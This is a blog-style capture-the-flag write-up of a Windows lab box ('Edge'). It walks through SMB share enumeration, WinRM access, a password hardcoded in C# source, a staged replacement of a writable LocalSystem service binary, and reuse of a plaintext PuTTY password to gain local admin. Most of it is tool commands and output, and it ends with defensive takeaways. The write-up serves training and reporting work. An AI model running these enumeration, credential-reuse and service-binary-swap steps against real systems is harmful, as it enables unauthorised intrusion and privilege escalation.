---
layout: post
title: "nighthawk - HackSmarter - Edge"
date: 2026-12-06
description: "Assume-breach workstation: readable-writable operations share, a scheduled health-check script, leaked C# source with a hardcoded VDI login, writable LocalSystem service binary, and PuTTY sessions holding the local admin password."
---

## Description

Assume-breach Windows workstation. One credential, no exploit chain, and a single host:
`VANTARAOPS` (`10.0.28.242`, Windows 11 / Server 2025 Build 26100, workgroup `VantaraOps`, SMB
signing **disabled**). The box is the "plant operations" side of a fake industrial company:
an operations share, a VDI portal, and a monitoring service — each of which leaks the next
credential.

Starting credential:

```text
jmorris:Fabricat!on2024
```

![](/assets/img/hacksmarter/edge/01.webp)

Chain:

```text
jmorris ──WinRM──▶ C:\Program Files\Vantara\OperationsPortal\VantaraOpsPortal.cs
        │                                    │ (hardcoded check)
        │                                    ▼
        └──── RDP ──▶ Plant Operations VDI ──▶ svc_vdi:V@ntara#Ops1
                                              │
                       VantaraMonitor.exe (LocalSystem, svc_vdi has F) ── swap, gated on restart
                                              │
                       C:\Users\svc_vdi\Documents\putty.conf
                                              ▼
                            svc_vdi_mgmt:56tyghbn%^TYGHBN ──▶ local admin ──▶ root.txt
```

## Enumeration

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Edge]
└─$ nxc smb 10.0.28.242 -u jmorris -p 'Fabricat!on2024'
SMB  10.0.28.242  445  VANTARAOPS  [*] Windows 11 / Server 2025 Build 26100 x64 (name:VANTARAOPS) (domain:VantaraOps) (signing:False) (SMBv1:False) (Null Auth:True)
SMB  10.0.28.242  445  VANTARAOPS  [+] VantaraOps\jmorris:Fabricat!on2024
```

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Edge]
└─$ nxc smb 10.0.28.242 -u jmorris -p 'Fabricat!on2024' --shares
SMB  10.0.28.242  445  VANTARAOPS  [*] Windows 11 / Server 2025 Build 26100 x64 (name:VANTARAOPS) (domain:VantaraOps) (signing:False) (SMBv1:False) (Null Auth:True)
SMB  10.0.28.242  445  VANTARAOPS  [+] VantaraOps\jmorris:Fabricat!on2024
SMB  10.0.28.242  445  VANTARAOPS  [*] Enumerated shares
SMB  10.0.28.242  445  VANTARAOPS  Share        Permissions    Remark
SMB  10.0.28.242  445  VANTARAOPS  -----        -----------    ------
SMB  10.0.28.242  445  VANTARAOPS  ADMIN$                      Remote Admin
SMB  10.0.28.242  445  VANTARAOPS  C$                          Default share
SMB  10.0.28.242  445  VANTARAOPS  IPC$         READ           Remote IPC
SMB  10.0.28.242  445  VANTARAOPS  VantaraOps   READ,WRITE     Vantara Industries Operations Share
```

Two things jump out: SMB signing is off, and a regular user has **write** access to the
operations share.

![](/assets/img/hacksmarter/edge/02.webp)

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Edge]
└─$ smbclient \\\\10.0.28.242\\VantaraOps -U jmorris
Password for [WORKGROUP\jmorris]:
Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Sun May 10 13:40:06 2026
  ..                                  DHS        0  Sun May 10 13:39:52 2026
  Finance                             D        0  Sat May  9 17:48:32 2026
  HR                                  D        0  Sat May  9 17:41:31 2026
  IT                                  D        0  Sat May  9 17:41:31 2026
  Logs                                D        0  Fri May  8 18:33:38 2026
  Production                          D        0  Sat May  9 17:41:32 2026
  README.txt                          A      302  Sat May  9 22:49:18 2026
  Reports                             D        0  Sat May  9 11:57:36 2026
  Safety                              D        0  Sat May  9 17:41:32 2026
  Scripts                             D        0  Fri May  8 18:33:38 2026
  Templates                           D        0  Sat May  9 17:41:33 2026
```

![](/assets/img/hacksmarter/edge/03.webp)

`Safety` held incident paperwork; `Scripts` held something more useful — a health-check script
that maps the same share and writes logs to it:

```shell
smb: \Safety\> mget *
getting file \Safety\emergency_procedures.txt of size 1034 as emergency_procedures.txt (0.7 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \Safety\incident_log_2024.txt of size 814 as incident_log_2024.txt (0.8 KiloBytes/sec) (average 0.6 KiloBytes/sec)
smb: \Safety\> cd ..
smb: \> cd Scripts\
smb: \Scripts\> dir
  .                                   D        0  Fri May  8 18:33:38 2026
  ..                                  D        0  Sun May 10 13:40:06 2026
  workstation_health.bat              A      844  Sat May  9 22:49:18 2026
smb: \Scripts\> mget workstation_health.bat
getting file \Scripts\workstation_health.bat of size 844 as workstation_health.bat (0.5 KiloBytes/sec) (average 0.6 KiloBytes/sec)
```

![](/assets/img/hacksmarter/edge/04.webp)

```bat
@echo off
:: Vantara Industries ? Workstation Health Monitor
:: Version 2.1 | IT Operations | Do not modify without change ticket
:: ScheduledTask: VANTARA\WorkstationHealthCheck

setlocal

set LOGDIR=\\%COMPUTERNAME%\VantaraOps\Logs
set LOGFILE=%LOGDIR%\healthcheck_%USERNAME%_%COMPUTERNAME%.log
set TIMESTAMP=%DATE% %TIME%

:: ?? System checks ?????????????????????????????????????????????????????????
echo [%TIMESTAMP%] Health check started >> "%LOGFILE%" 2>&1
net statistics workstation >> "%LOGFILE%" 2>&1
whoami >> "%LOGFILE%" 2>&1

:: ?? Drive mapping ?????????????????????????????????????????????????????????
net use Z: \\%COMPUTERNAME%\VantaraOps /persistent:no >> "%LOGFILE%" 2>&1

:: ?? Completion ???????????????????????????????????????????????????????????
echo [%TIMESTAMP%] Health check complete >> "%LOGFILE%" 2>&1

endlocal
```

![](/assets/img/hacksmarter/edge/05.webp)

A scheduled task runs this script, and the script lives on a share that `jmorris` can write
to. That is a "write-anywhere-it-runs" primitive if the task runs as somebody better than a
standard user — worth remembering, but it was not the path taken here.

## Foothold

WinRM is open to a plain user, and `jmorris` lands with `Pwn3d!`:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Edge]
└─$ nxc winrm 10.0.28.242 -u jmorris -p 'Fabricat!on2024'
WINRM  10.0.28.242  5985  VANTARAOPS  [*] Windows 11 / Server 2025 Build 26100 x64 (name:VANTARAOPS) (domain:VantaraOps)
WINRM  10.0.28.242  5985  VANTARAOPS  [+] VantaraOps\jmorris:Fabricat!on2024 (Pwn3d!)
```

The same run also confirmed the machine has local service accounts — `svc_monitor`,
`svc_deploy`, `svc_vdi_mgmt` — all of which rejected the password we had:

```text
SMB  10.0.28.242  445  VANTARAOPS  [-] VantaraOps\svc_monitor:Fabricat!on2024  STATUS_LOGON_FAILURE
SMB  10.0.28.242  445  VANTARAOPS  [-] VantaraOps\svc_deploy:Fabricat!on2024   STATUS_LOGON_FAILURE
SMB  10.0.28.242  445  VANTARAOPS  [-] VantaraOps\svc_vdi_mgmt:Fabricat!on2024  STATUS_LOGON_FAILURE
```

![](/assets/img/hacksmarter/edge/06.webp)

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Edge]
└─$ evil-winrm -i 10.0.28.242 -u jmorris -p 'Fabricat!on2024'

Evil-WinRM shell v3.7
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> whoami
vantaraops\jmorris
```

![](/assets/img/hacksmarter/edge/07.webp)

## Privilege escalation — source code in Program Files

`C:\Program Files\Vantara\OperationsPortal` ships with the **source** next to the binary:

```text
C:\Program Files\Vantara\OperationsPortal> dir
05/08/2026  05:36 PM    <DIR>          data
05/08/2026  05:36 PM    <DIR>          logs
05/09/2026  11:05 AM               339 apply_shell_override.ps1
05/10/2026  04:52 PM               773 build.bat
05/10/2026  04:37 PM               819 build.rsp
05/11/2026  12:27 AM            72,018 VantaraOpsPortal.cs
05/11/2026  12:27 AM            60,928 VantaraOpsPortal.exe
05/08/2026  05:26 PM               125 VantaraOpsPortal.exe.txt
```

![](/assets/img/hacksmarter/edge/08.webp)

`evil-winrm`'s `download` pulls it back:

```shell
*Evil-WinRM* PS C:\Program Files\Vantara\OperationsPortal> download VantaraOpsPortal.cs
Info: Downloading C:\Program Files\Vantara\OperationsPortal\VantaraOpsPortal.cs to VantaraOpsPortal.cs
Info: Download successful!
```

![](/assets/img/hacksmarter/edge/09.webp)

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Edge]
└─$ cat VantaraOpsPortal.cs| grep -i password
            var passBox = new PasswordBox { Height=40, FontSize=13,
                if (userBox.Text.Trim().ToLower() == "svc_vdi" && passBox.Password == "V@ntara#Ops1")
            fs.Children.Add(T("Password", 11, FontWeights.Normal, MUTED, HorizontalAlignment.Left, new Thickness(0,0,0,6)));
```

![](/assets/img/hacksmarter/edge/10.webp)

The portal compares the entered password against a **literal**. No hashing, no directory
lookup — so the credential in the binary is not just a hint, it's the account:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Edge]
└─$ nxc smb 10.0.28.242 -u svc_vdi -p 'V@ntara#Ops1'
SMB  10.0.28.242  445  VANTARAOPS  [*] Windows 11 / Server 2025 Build 26100 x64 (name:VANTARAOPS) (domain:VantaraOps) (signing:False) (SMBv1:False) (Null Auth:True)
SMB  10.0.28.242  445  VANTARAOPS  [+] VantaraOps\svc_vdi:V@ntara#Ops1
```

![](/assets/img/hacksmarter/edge/11.webp)

### RDP → the VDI kiosk

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Edge]
└─$ nxc rdp 10.0.28.242 -u svc_vdi -p 'V@ntara#Ops1'
RDP  10.0.28.242  3389  VANTARAOPS  [*] Windows 10 or Windows Server 2016 Build 26100 (name:VANTARAOPS) (domain:VantaraOps) (nla:True)
RDP  10.0.28.242  3389  VANTARAOPS  [+] VantaraOps\svc_vdi:V@ntara#Ops1 (Pwn3d!)
```

![](/assets/img/hacksmarter/edge/12.webp)

RDP lands on a kiosk, not a desktop: **Plant Operations VDI — Secure Remote Terminal,
Plant 2 — CNC Division**. The portal's own login box appears, and it accepts the same
`svc_vdi` credential we pulled out of the source:

![](/assets/img/hacksmarter/edge/13.webp)

![](/assets/img/hacksmarter/edge/14.webp)

Behind the kiosk is an operator desktop with cmd windows already sitting at `C:\Scripts`,
running as `vantaraops\svc_vdi`:

![](/assets/img/hacksmarter/edge/15.webp)

### LocalSystem service with a writable binary

```bat
C:\Scripts>whoami
vantaraops\svc_vdi

C:\Scripts>reg query "HKLM\SYSTEM\CurrentControlSet\Services" /s /v ImagePath | findstr /i "Vantara"
HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\VantaraMonitor
    ImagePath    REG_EXPAND_SZ    C:\ProgramData\VantaraMonitor\VantaraMonitor.exe

C:\Scripts>sc qc VantaraMonitor
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: VantaraMonitor
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 2   AUTO_START
        ERROR_CONTROL      : 1   NORMAL
        BINARY_PATH_NAME   : C:\ProgramData\VantaraMonitor\VantaraMonitor.exe
        LOAD_ORDER_GROUP   :
        TAG                : 0
        DISPLAY_NAME       : Vantara Infrastructure Monitor
        DEPENDENCIES       :
        SERVICE_START_NAME : LocalSystem
```

![](/assets/img/hacksmarter/edge/16.webp)

A `LocalSystem`, `AUTO_START` service whose binary sits in `C:\ProgramData` — a user-writable
directory by default. The ACL confirms it:

```bat
C:\Scripts>icacls C:\ProgramData\VantaraMonitor\VantaraMonitor.exe
C:\ProgramData\VantaraMonitor\VantaraMonitor.exe VANTARAOPS\svc_vdi:(I)(F)
                                                 NT AUTHORITY\SYSTEM:(I)(F)
                                                 BUILTIN\Administrators:(I)(F)
                                                 BUILTIN\Users:(I)(RX)
```

`svc_vdi` has full control of the file — but not of the service. Overwriting a running
executable fails, so the trick is to rename it first (allowed while running), then drop a
payload in its place:

```bat
C:\Scripts>move C:\ProgramData\VantaraMonitor\VantaraMonitor.exe C:\ProgramData\VantaraMonitor\VantaraMonitor.exe.txt
        1 file(s) moved.

C:\Scripts>copy .\pain.exe C:\ProgramData\VantaraMonitor\VantaraMonitor.exe
        1 file(s) copied.
```

![](/assets/img/hacksmarter/edge/17.webp)

And then we hit the wall: starting the service needs rights `svc_vdi` does not have.

```bat
C:\Scripts>sc config VantaraMonitor binpath= "C:\Scripts\pain.exe"
[SC] OpenService FAILED 5:
Access is denied.

C:\Scripts>sc stop VantaraMonitor
[SC] OpenService FAILED 5:
Access is denied.

C:\Scripts>sc start VantaraMonitor
[SC] StartService: OpenService FAILED 5:
Access is denied.
```

The primitive is real — **file write on a LocalSystem auto-start binary** — but it is gated on
something we cannot trigger: a service restart we can't request, or a reboot we don't have.
It converts the moment the host reboots or the monitor's own recovery policy kicks in. On an
engagement that's worth reporting as a standing foothold even when you can't fire it yourself.

### The pivot instead

With no service control, the way forward was in `svc_vdi`'s own profile:

```bat
C:\Users\svc_vdi.VANTARAOPS\Documents>dir
05/09/2026  12:34 PM             1,161 putty.conf

C:\Users\svc_vdi.VANTARAOPS\Documents>type putty.conf
$session = "VDI-MGMT"

New-Item -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name HostName   -Value "10.10.10.25"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Protocol   -Value "ssh"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PortNumber -Value 22
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name UserName   -Value "svc_vdi_mgmt"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TerminalType -Value "xterm"
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Compression  -Value 1
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name TryAgent     -Value 1
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name PingInterval -Value 30
Set-ItemProperty -Path "HKCU:\Software\SimonTatham\PuTTY\Sessions\$session" -Name Password     -Value "56tyghbn%^TYGHBN"

Write-Host "PuTTY session '$session' created."
```

![](/assets/img/hacksmarter/edge/18.webp)

A PuTTY session definition written into the registry by a provisioning script — password in
plaintext, in a file, in a user profile:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Edge]
└─$ nxc smb 10.0.28.242 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN'
SMB  10.0.28.242  445  VANTARAOPS  [*] Windows 11 / Server 2025 Build 26100 x64 (name:VANTARAOPS) (domain:VantaraOps) (signing:False) (SMBv1:False) (Null Auth:True)
SMB  10.0.28.242  445  VANTARAOPS  [+] VantaraOps\svc_vdi_mgmt:56tyghbn%^TYGHBN (Pwn3d!)
```

![](/assets/img/hacksmarter/edge/19.webp)

`svc_vdi_mgmt` is a local administrator:

```shell
┌──(n16hth4wk㉿n16hth4wk-sec)-[~/Documents/HackSmarter/Edge]
└─$ evil-winrm -i 10.0.28.242 -u svc_vdi_mgmt -p '56tyghbn%^TYGHBN'

Evil-WinRM shell v3.7
*Evil-WinRM* PS C:\Users\svc_vdi_mgmt\Documents> cd \Users\Ad*\Des*
*Evil-WinRM* PS C:\Users\Administrator\Desktop> dir
-a---   11/14/2024   1:03 AM        470 EC2 Feedback.url
-a---   11/14/2024   1:03 AM        501 EC2 Microsoft Windows Guide.url
-a---    5/8/2026   5:15 PM       2355 Microsoft Edge.lnk
-a---   5/11/2026  11:30 AM         60 root.txt

*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
Its_N0t_a Bug its a F3atur3
```

![](/assets/img/hacksmarter/edge/20.webp)

## Takeaways

- **SMB signing off plus a writable share is two findings, not one.** Signing off invites
  relay; the `VantaraOps` share is where the scheduled task's script lives, so "can write" is
  "can influence what runs". Neither was needed here, but both are reportable on their own.
- **Source code next to the binary is a credential store.** `VantaraOpsPortal.cs` was readable
  by a standard user in `Program Files`, and its login check compared the password to a string
  literal. `VANTARAOPS\svc_vdi` was not cracked — it was read.
- **Compare passwords against the directory, not against literals.** The kiosk "authentication"
  is UI theatre: it validates a constant, so the account behind it can never be rotated
  without a rebuild.
- **Installed-in-ProgramData services are an escalation waiting for a restart.** The
  `svc_vdi:(F)` ACE on a LocalSystem auto-start binary is full privilege escalation on paper;
  we could stage the swap but not trigger it (`OpenService FAILED 5`). Report the file
  permission, and be precise that the gate is a restart you don't control — don't claim SYSTEM
  you never held.
- **Provisioning artifacts leak more than config.** The PuTTY session in
  `svc_vdi\Documents\putty.conf` carried `svc_vdi_mgmt`'s password in cleartext *and* the
  management host it belongs to (`10.10.10.25:22`) — a second target handed over for free.
  Session files, `*.rdp`, `unattend.xml`, and `.ps1` provisioning scripts belong in the same
  sweep as `web.config`.
